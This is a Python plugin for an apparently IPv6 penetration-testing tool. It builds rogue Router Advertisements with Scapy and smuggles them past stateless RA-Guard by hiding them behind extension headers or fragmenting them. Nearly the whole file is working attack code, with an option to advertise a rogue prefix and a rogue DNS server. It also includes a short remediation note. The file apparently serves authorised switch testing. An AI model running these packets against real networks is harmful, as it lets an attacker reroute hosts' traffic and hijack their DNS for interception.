"""RA-Guard evasion via extension headers / fragmentation (survey 2.3).

Root cause: a stateless RA-Guard (RFC 6105) decides to drop a frame by finding the
ICMPv6 type (134 = RA) at a fixed offset. RFC 7113 shows this is defeatable: hide the
RA behind an extension-header chain so the type no longer sits where a naive filter
looks, or fragment the packet so the ICMPv6 header is not in the first fragment at all.
A compliant RA-Guard must walk the full header chain and drop incomplete first
fragments (RFC 7113); this module is how you prove whether a given switch actually does.
"""
from __future__ import annotations

from scapy.layers.inet6 import (
    ICMPv6ND_RA,
    ICMPv6NDOptPrefixInfo,
    ICMPv6NDOptRDNSS,
    ICMPv6NDOptSrcLLAddr,
    IPv6,
    PadN,
)

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class RAGuardEvasion(AttackPlugin):
    id = "exthdr-raguard-evasion"
    name = "RA-Guard evasion (extension headers / fragmentation)"
    category = "exthdr"
    aliases = ("raguard-evasion", "raguard-bypass")
    description = (
        "Smuggle a rogue RA past a stateless RA-Guard by hiding it behind a Destination "
        "Options header or splitting it across fragments (RFC 7113)."
    )
    survey_ref = "2.3"
    rfc_refs = ("RFC 6105", "RFC 7113", "RFC 8200 Sec 4")
    efficacy = (
        "Only against a stateless RA-Guard that does not parse past extension headers or "
        "reassemble fragments (RFC 7113); an RFC 7113-compliant or stateful guard blocks it."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("method", "evasion technique", default="dstopt",
                         choices=["dstopt", "double-dstopt", "hbh", "frag", "hbh-frag"]),
            PluginOption("prefix", "prefix advertised by the smuggled RA (pref/len)",
                         default="2001:db8:dead:beef::/64"),
            PluginOption("lifetime", "router lifetime (s)", default=1800, type=int),
            PluginOption("rdnss", "optional rogue RDNSS IPv6 address in the smuggled RA",
                         default=None),
            PluginOption("fragsize", "bytes per fragment for method=frag; must exceed the "
                         "48-byte unfragmentable header so the RA lands in a later fragment",
                         default=64, type=int),
        ]

    def _ra_payload(self, ctx: AttackContext):
        src_mac = ctx.src_mac
        prefix, _, plen = ctx.opt("prefix", "2001:db8:dead:beef::/64").partition("/")
        plen = int(plen or 64)
        lifetime = int(ctx.opt("lifetime", 1800))
        ra = (ICMPv6ND_RA(routerlifetime=lifetime, prf=1, chlim=64)
              / ICMPv6NDOptPrefixInfo(prefixlen=plen, prefix=prefix, L=1, A=1,
                                      validlifetime=lifetime, preferredlifetime=lifetime))
        rdnss = ctx.opt("rdnss")
        if rdnss:
            ra /= ICMPv6NDOptRDNSS(lifetime=lifetime or 0, dns=[rdnss])
        return ra / ICMPv6NDOptSrcLLAddr(lladdr=src_mac)

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        src_ip = ctx.src_ip
        method = ctx.opt("method", "dstopt")
        ip = IPv6(src=src_ip, dst=wire.ALL_NODES, hlim=255)
        ra = self._ra_payload(ctx)
        # Filler extension headers that naive stateless RA-Guard implementations fail to walk.
        def dst_filler():
            return wire.dest_opts([PadN(optdata=b"\x00" * 6)])

        def hbh_filler():
            return wire.hop_by_hop([PadN(optdata=b"\x00" * 6)])

        if method in ("frag", "hbh-frag"):
            # fragment6 keeps the 48-byte IPv6+Fragment header in every piece and splits
            # only what follows; a fragSize at/under 48 cannot split and yields one intact
            # packet (no evasion), so clamp above it to force a real split.
            fragsize = max(56, int(ctx.opt("fragsize", 64)))
            inner = (ip / hbh_filler() / ra) if method == "hbh-frag" else (ip / dst_filler() / ra)
            frags = wire.fragment_chain(inner, fragsize=fragsize)
            return [wire.ether_for(wire.ALL_NODES, src_mac) / f for f in frags]

        eth = wire.ether_for(wire.ALL_NODES, src_mac)
        if method == "double-dstopt":
            return [eth / ip / dst_filler() / dst_filler() / ra]
        if method == "hbh":
            return [eth / ip / hbh_filler() / ra]
        return [eth / ip / dst_filler() / ra]

    def remediation(self) -> str:
        return (
            "Use an RA-Guard implementation that walks the entire extension-header chain "
            "and drops first fragments that do not contain the full upper-layer header "
            "(RFC 7113); consider dropping overlapping fragments (RFC 5722, RFC 6980)."
        )
